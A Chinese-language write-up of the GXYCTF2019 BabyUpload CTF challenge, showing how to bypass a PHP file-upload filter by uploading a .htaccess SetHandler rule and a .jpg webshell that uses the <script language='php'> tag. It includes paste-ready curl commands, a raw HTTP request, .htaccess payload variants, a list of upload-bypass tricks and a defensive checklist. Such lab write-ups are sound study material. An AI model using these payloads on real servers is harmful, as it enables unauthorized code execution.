---
title: "【web】 GXYCTF2019-BabyUpload .htaccess SetHandler + script 标签三件套绕过"
date: 2026-12-30 11:05:00
tags:
  - CTF
  - 文件上传
  - .htaccess
  - SetHandler
  - 黑名单绕过
  - PHP5.6
categories: CTF2-CTF-web
---

# [GXYCTF2019] BabyUpload — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | GXYCTF 2019 |
| 题目名称 | BabyUpload |
| 平台 | CTF2（`env.ctf2.wetolink.com` 动态靶机，带倒计时） |
| 分类 | WEB / 文件上传 / **文件内容检查绕过**、**服务端特性绕过**、**黑名单绕过** |
| 难度 | 简单（1 分，1120 人解出） |
| 后端指纹 | 响应头 `X-Powered-By: PHP/5.6.23`、404 页 `Apache/2.4.10 (Debian)`、前置 `Server: openresty` |
| 上传落地 | `/var/www/html/upload/md5($_SESSION['user'])/文件名` |
| 考点 | 后缀黑名单只查 `ext` 是否含 `ph` → 用 `.htaccess` 改 Apache handler；内容禁 `<?` → PHP 5.6 的 `<script language="php">` 等价标签；`$_FILES['type']` 客户端可伪造 |
| 工具 | PowerShell + `curl.exe`（Windows 自带） |

## 二、考点判断

打开靶机只有一个裸上传表单（`<input type="file" name="uploaded">`），无任何其他功能：

```html
<form action="" method="post" enctype="multipart/form-data">
上传文件<input type="file" name="uploaded" />
<input type="submit" name="submit" value="上传" />
</form>
```

平台给的三个二级标签已经把方向写明了：**黑名单绕过 + 服务端特性绕过 + 文件内容检查绕过**。也就是说：单一木马传不上去（后缀、类型、内容三道关都会拦），但"改服务端解析规则"这条路是被允许的。

按源码把过滤链拆开，正好得到三条互相独立的绕过点：

| # | 源码检查 | 含义 | 绕过 |
|---|---|---|---|
| ① | `preg_match("/ph/i", strtolower($uploaded_ext))` | 后缀里出现 `ph` 就死：`.php` `.phtml` `.pht` `.php5` `.phar` 全禁 | 用**后缀里天生没有 ph** 的文件 → `.htaccess`（`ext = htaccess`） |
| ② | `$type == "image/jpeg" \|\| "image/pjpeg"` 且 `size < 2048` | 只认客户端声明的 MIME，且体积有上限 | 请求里写死 `Content-Type: image/jpeg`；载荷几百字节 |
| ③ | `preg_match("/\<\?/i", $content)` | 文件内容里出现 `<?` 就死 | PHP 5.6 支持古早标签 `<script language="php">…</script>`，一个 `<` + `?` 相邻组合都不出现 |

**结论**：先传 `.htaccess`（内容 `SetHandler application/x-httpd-php`），把整个上传目录交给 mod_php；再传一个 `.jpg`，里面写 `<script language="php">` 的 PHP 代码；访问这个 jpg，它就被当 PHP 执行。

> 关键前提：后端必须是 **Apache**。本题 404 页来自 `Apache/2.4.10 (Debian)`，前置只是 openresty 反代 —— 反代不吃 `.htaccess`，但请求最终交给 Apache，所以 `.htaccess` 依然生效。若靶机本体是 Nginx，这条打法直接作废。

## 三、攻击流程（三步）

1. **改解析规则**：上传 `.htaccess`，内容 `SetHandler application/x-httpd-php`。
   `SetHandler` 是"对**本目录下所有文件**生效"的处理器指定，不看扩展名，因此同目录任意文件都被交给 mod_php。
2. **传马**：上传 `shell.jpg`，内容
   `<script language="php">echo file_get_contents("/flag");</script>`
   不用 `system/exec` —— 镜像 `php.ini` 的 `disable_functions` 把 `system,exec,shell_exec,popen,proc_open,passthru` 全封了，读文件走 `file_get_contents` 最稳。
3. **触发**：GET `http://靶机/upload/<md5>/shell.jpg`，PHP 执行，回显 `/flag`。

**唯一硬约束**：两次上传必须落在同一个 `upload/<md5>` 目录。目录名是 `md5($_SESSION['user'])`，由 Cookie 的 `PHPSESSID` 决定 —— 会话不保，两个文件就分居两地，`.htaccess` 管不到马。这是本题最容易翻车的地方。

## 四、实录（真实终端过程）

工作目录 `C:\Users\86133\Desktop\babyupload`，先造两个载荷文件（`-Encoding ASCII`、`-NoNewline`，避免 BOM 污染 `.htaccess`）：

```powershell
$BASE = "https://lvvpvfkikvrbr6e4s4vtjs3p6a.env.ctf2.wetolink.com"
#生成 .htaccess 文件。
# SetHandler application/x-httpd-php：Apache 规则，**当前目录下所有文件，全部交给 PHP 解析执行
# -NoNewline：不要自动换行，避免多余字符；-Encoding ASCII 保证编码不乱，防止上传后配置失效。
# 前提：服务器开启了 AllowOverride，允许 .htaccess 生效，这道题给了这个条件。
$D = "$env:USERPROFILE\Desktop\babyupload"; New-Item -ItemType Directory -Path $D -Force | Out-Null
Set-Content -Path "$D\.htaccess" -Value 'SetHandler application/x-httpd-php' -NoNewline -Encoding ASCII
#生成图片马 shell.jpg。
Set-Content -Path "$D\shell.jpg" -Value '<script language="php">echo 
file_get_contents("/flag");</script>' -NoNewline -Encoding ASCII
cd $D
```

### 第 1 发：传 `.htaccess`

```powershell
# curl的-c（--cookie-jar）含义：**把服务器本次响应头 `Set-Cookie` 下发的 cookie，保存到这个文件里
# 第一次上传 `.htaccess` 的时候，服务返回 `Set-Cookie: #PHPSESSID=25fb9c7df6989d9e1c70a9d54de463; path=/`，curl 就把这条 cookie 写入 `ck.txt`。
curl.exe -s -i -c ck.txt -b ck.txt -F "uploaded=@.htaccess;type=image/jpeg;filename=.htaccess" $BASE/
```

```
HTTP/1.1 200 OK
Server: openresty
Content-Type: text/html
Content-Length: 349
Set-Cookie: PHPSESSID=25fb9c7df6989d9e1c70a9d91431cebf; path=/
X-Powered-By: PHP/5.6.23
Strict-Transport-Security: max-age=31536000

...（表单 HTML）...
/var/www/html/upload/431e65ba8e914747f7b72b99d54de463/.htaccess succesfully uploaded!
```

要点三条：`Set-Cookie` 里拿到了 `PHPSESSID`；`X-Powered-By: PHP/5.6.23` 直接确认了版本（`<script language="php">` 有戏）；回显末尾吐出了**服务端绝对路径**，`upload/` 后那串 md5 就是本次会话目录。

### 第 2 发：传马（同一个 cookie 文件）

```powershell
curl.exe -s -i -c ck.txt -b ck.txt -F "uploaded=@shell.jpg;type=image/jpeg;filename=shell.jpg" $BASE/
```

```
HTTP/1.1 200 OK
...
/var/www/html/upload/431e65ba8e914747f7b72b99d54de463/shell.jpg succesfully uploaded!
```

两次 md5 都是 `431e65ba8e914747f7b72b99d54de463` —— **会话保住了**，`.htaccess` 与马同目录，前置条件成立。

### 第 3 发：访问马

```powershell
curl.exe -s -b ck.txt "$BASE/upload/431e65ba8e914747f7b72b99d54de463/shell.jpg"
```

```
CTF2{002acef4-7388-4596-8053-8fb0a5ae3b4e}
```

## 五、完整直通命令（可粘贴）

```powershell
$BASE = "https://<你的靶机域名>"
$D = "$env:USERPROFILE\Desktop\babyupload"; New-Item -ItemType Directory -Path $D -Force | Out-Null
Set-Content -Path "$D\.htaccess" -Value 'SetHandler application/x-httpd-php' -NoNewline -Encoding ASCII
Set-Content -Path "$D\shell.jpg" -Value '<script language="php">echo file_get_contents("/flag");</script>' -NoNewline -Encoding ASCII
cd $D
# 1. 传 .htaccess（-c -b 成对出现，负责腌住 cookie）
curl.exe -s -i -c ck.txt -b ck.txt -F "uploaded=@.htaccess;type=image/jpeg;filename=.htaccess" $BASE/
# 2. 拿回显里的 md5，替换下面这行
$MD5 = "431e65ba8e914747f7b72b99d54de463"
# 3. 传马
curl.exe -s -i -c ck.txt -b ck.txt -F "uploaded=@shell.jpg;type=image/jpeg;filename=shell.jpg" $BASE/
# 4. 触发
curl.exe -s -b ck.txt "$BASE/upload/$MD5/shell.jpg"
```

抄 md5 时用 `$MD5 = "…"` 变量接住，避免"尖括号一起抄"这类手工失误。

### Burp 原始请求包（两次请求，Cookie 必须相同）

```http
POST / HTTP/1.1
Host: <靶机域名>
Cookie: PHPSESSID=25fb9c7df6989d9e1c70a9d91431cebf
Content-Type: multipart/form-data; boundary=----abc

------abc
Content-Disposition: form-data; name="uploaded"; filename=".htaccess"
Content-Type: image/jpeg

SetHandler application/x-httpd-php
------abc--
```

第二次同 Cookie，只换 `filename="shell.jpg"` 和正文。

## 六、踩坑 / 对照记录

2. **会话不保（第二大坑）**：不带 `-c/-b`，每次请求 `md5($_SESSION['user'])` 都是新的，`.htaccess` 和马分居 → 访问 jpg 只返回源码原文。判据：两次回显里的 32 位 md5 是否相同。
3. **`SetHandler` 会把 `.htaccess` 自己也交给 PHP 解析**：直接访问 `.htaccess` 报 **500** 是正常现象，不代表配置失败，只要 jpg 能执行就成。
4. **内容禁 `<?`，不是禁 php**：`<?php`、`<?=` 都死；`<script language="php">` 不含 `<` + `?` 相邻组合，能过。
5. **`<script language="php">` 只在 PHP 5.x 有效**，PHP 7.0 起该语法被移除。本题 `X-Powered-By: PHP/5.6.23` 才成立；遇 PHP 7/8 换 `.htaccess` 里 `php_value auto_prepend_file /flag`（连马都不用传）。
6. **体积必须 < 2048**：超限会落到"上传类型也太露骨了吧！"分支（详见附录 D 的补充对照）。
7. **`cmd.exe` 里不能直接写 `<`**：`<` 是重定向符号，URL 必须加引号；PowerShell 双引号内虽安全，但一样别带尖括号。
8. **`disable_functions` 封了命令执行**：`system / exec / shell_exec / popen / proc_open / passthru` 全禁，马只能写文件读取类函数（`file_get_contents`、`scandir`、`show_source`）。
9. **`Set-Content` 一定要 `-Encoding ASCII -NoNewline`**：带 BOM 的 `.htaccess` 会让 Apache 报 `Invalid command '\xef\xbb\xbfSetHandler'`，整条规则静默失效。

## 七、知识点总结

### 7.1 三道防线的本质缺陷

| 防线 | 写法 | 缺陷 |
|---|---|---|
| 后缀黑名单 | `substr($name, strrpos($name,'.')+1)` + `/ph/i` | 黑名单永远列不全；"取最后一个点之后"的实现让 `.htaccess`（点在最前）天然绕过；`.php.`、`.php::$DATA` 等尾部变形也常可绕 |
| MIME 校验 | `$_FILES['uploaded']['type']` | 该值完全来自请求体的 part `Content-Type`，客户端随便写 |
| 内容校验 | `preg_match("/\<\?/i")` | 只封一种标签写法；PHP 标签家族有 `<?php`、`<?`、`<?=`、`<script language="php">`（≤5.6） |

### 7.2 `.htaccess` 能干什么（上传题高频武器）

```apache
SetHandler application/x-httpd-php          # 本目录所有文件交给 mod_php
AddType application/x-httpd-php .jpg        # 只针对指定扩展名
AddHandler application/x-httpd-php .txt
php_value auto_prepend_file /flag           # 访问任意文件前先包含 /flag
php_value auto_append_file  /flag
```

生效前提：后端为 Apache，且 `AllowOverride` 允许 `.htaccess`（通常 `All`），目录可写。**Nginx / 纯反代不读 `.htaccess`**。

### 7.3 为什么"改解析规则"比"藏后缀"稳

藏后缀（`.jpg`、双写、`::$DATA`）依赖解析器的实现细节与版本，随环境漂移；改 handler 是**改变服务端行为本身**，一旦 `.htaccess` 落地，同目录所有文件都按 PHP 走，与扩展名无关。这也是本题标签里"服务端特性绕过"的落点。

### 7.4 上传绕过手段全景

- **客户端类**：改 `Content-Type`、改 `filename`、加 `Content-Length`
- **后缀类**：大小写（`.PhP`）、末尾点/空格（Windows 自动去点）、`::$DATA`（NTFS ADS）、双写（`.pphphp`）、`.htaccess` / `.user.ini`、`.phar`、路径穿越文件名（`../../x.php`）
- **内容类**：图片马（magic bytes 前置）、二次渲染绕过、`<script language="php">`、短标签、`.user.ini` 的 `auto_prepend_file` 指向 `php://filter`
- **解析类**：Apache 多后缀（`x.php.jpg` 在旧 `AddHandler` 配置下可解析）、Nginx `fastcgi_split_path_info` 错配（`x.jpg/x.php`）、`AddType` 与 `AddHandler` 的行为差异
- **竞态类**：先传后删的竞争上传（上传→访问→删除窗口）

### 7.5 防御视角（写报告/给甲方时用）

1. 后缀走**白名单**（只允许 `.jpg/.png/.gif`），不走上黑名单；
2. 落地**随机重命名**（`md5(rand())+白名单后缀`），丢弃原名；
3. **上传目录禁止执行**（Apache：目录级 `php_flag engine off` 或去掉 handler；Nginx：`location ^~ /upload/ { … }` 不交给 fastcgi）；
4. 内容做**真实类型检测**（`getimagesize` / `finfo`），不接受客户端 MIME；
5. 上传目录与站点**分域或分机**存放，杜绝"落地即可执行"；
6. `.htaccess` 默认不生效（`AllowOverride None`），或禁止用户写该文件；
7. `open_basedir`、`disable_functions` 兜底，压低一旦 getshell 的收益。

## 八、Flag

```
CTF2{002acef4-7388-4596-8053-8fb0a5ae3b4e}
```

原题镜像里的初始值（Dockerfile `ENV FLAG`）为 `GXY{WeII_done,you_got_my_she11}`；平台重新部署时 `echo $FLAG > /flag` 覆盖成平台格式，以实际回显为准。

## 附录 A：漏洞源码关键片段

源码地址：

https://raw.githubusercontent.com/imagin-sch/GXY_CTF/master/Web/babyupload/dockerfile/html/index.php
或者是https://github.com/imaginiso/GXY_CTF/tree/master/Web/babyupload

```php
$target_path   = getcwd() . "/upload/" . md5($_SESSION['user']);
$uploaded_ext  = substr($uploaded_name, strrpos($uploaded_name,'.') + 1);
$uploaded_size = $_FILES['uploaded']['size'];

if(preg_match("/ph/i", strtolower($uploaded_ext))){
    die("后缀名不能有ph！");
} else {
    if ((($_FILES["uploaded"]["type"] == "image/jpeg") ||
         ($_FILES["uploaded"]["type"] == "image/pjpeg")) && ($uploaded_size < 2048)) {
        $content = file_get_contents($uploaded_tmp);
        if(preg_match("/\<\?/i", $content)){
            die("诶，别蒙我啊，这标志明显还是php啊");
        } else {
            mkdir(iconv("UTF-8","GBK",$target_path), 0777, true);
            move_uploaded_file($uploaded_tmp, $t_path);
            echo "{$t_path} succesfully uploaded!";
        }
    } else {
        die("上传类型也太露骨了吧！");
    }
}
```

判断顺序：**先查后缀 → 再查类型/大小 → 最后查内容**。所以"后缀过了但类型没过"报的是 `上传类型也太露骨了吧！`，而不是内容报错。

## 附录 B：环境关键项

```
# Dockerfile
FROM sakadonohito/php5.6.23-apache
ENV FLAG=GXY{WeII_done,you_got_my_she11}
CMD sh -c "echo $FLAG > /flag && ... && apache2-foreground"

# php.ini
disable_functions = pcntl_*,system,exec,shell_exec,popen,proc_open,passthru,
                    symlink,link,syslog,imap_open,ld
```

## 附录 C：响应头里的信息量

| 头/字段 | 值 | 用途 |
|---|---|---|
| `Server` | `openresty` | 前置反代，说明真实后端另有其人 |
| `X-Powered-By` | `PHP/5.6.23` | 直接判版本 → 决定用 `<script language="php">` 还是 `auto_prepend_file` |
| `Set-Cookie` | `PHPSESSID=25fb…` | 目录名来源，必须复用 |
| 404 页 `address` | `Apache/2.4.10 (Debian)` | 确认后端是 Apache → `.htaccess` 有效 |
| 回显尾部 | `/var/www/html/upload/<md5>/…` | 泄露绝对路径 + 目录 md5 |

## 附录 D：补充对照（另发探测包验证过滤分支）

主流程只用到了"放行"分支，为了把三道防线各自钉死，另做了 7 组独立探测：

| 组 | 文件名 | 内容/类型 | 服务端回显 | 结论 |
|---|---|---|---|---|
| A | `probe.php` | `just text` | `后缀名不能有ph！` | ① 生效，`.php` 死 |
| B | `probe.phtml` | `just text` | `后缀名不能有ph！` | ① `.phtml` 也死 |
| C | `a.jpg` | `<?php echo 1;?>` | `诶，别蒙我啊，这标志明显还是php啊` | ③ 检测的是**内容** |
| D | `b.jpg` | 2100 字节 | `上传类型也太露骨了吧！` | ② `size < 2048` 是硬门槛 |
| E | `c.jpg` | `text/plain` | `上传类型也太露骨了吧！` | ② MIME 必须伪装 |
| F | `.htaccess` | `SetHandler …` | `…/.htaccess succesfully uploaded!` | ① 放行 |
| G | `d.jpg` | `<script language="php">…` | `…/d.jpg succesfully uploaded!` | ②③ 全部放行 |

## 附录 E：会话与目录对应关系

| 会话 | 落地方向 | 说明 |
|---|---|---|
| 主利用会话（`PHPSESSID=25fb9c7df6…`） | `upload/431e65ba8e914747f7b72b99d54de463/` | `.htaccess` 与 `shell.jpg` 同目录 → 解析成功 |
| 对照组 F | `upload/edfb9829162a6b40f7b8255f8cd00f1e/` | 独立会话，只传 `.htaccess` |
| 对照组 G | `upload/7274c0dee50156fc8d93b60c10b7950b/` | 独立会话，只传 `d.jpg` |
| 不带 Cookie 的请求 | 每次一个新的高熵 md5 | "`.htaccess` 不生效"的根因 |

> 收尾：靶机是动态环境，打完记得在页面点 **销毁环境**，别把 `.htaccess` 和马留在里面。
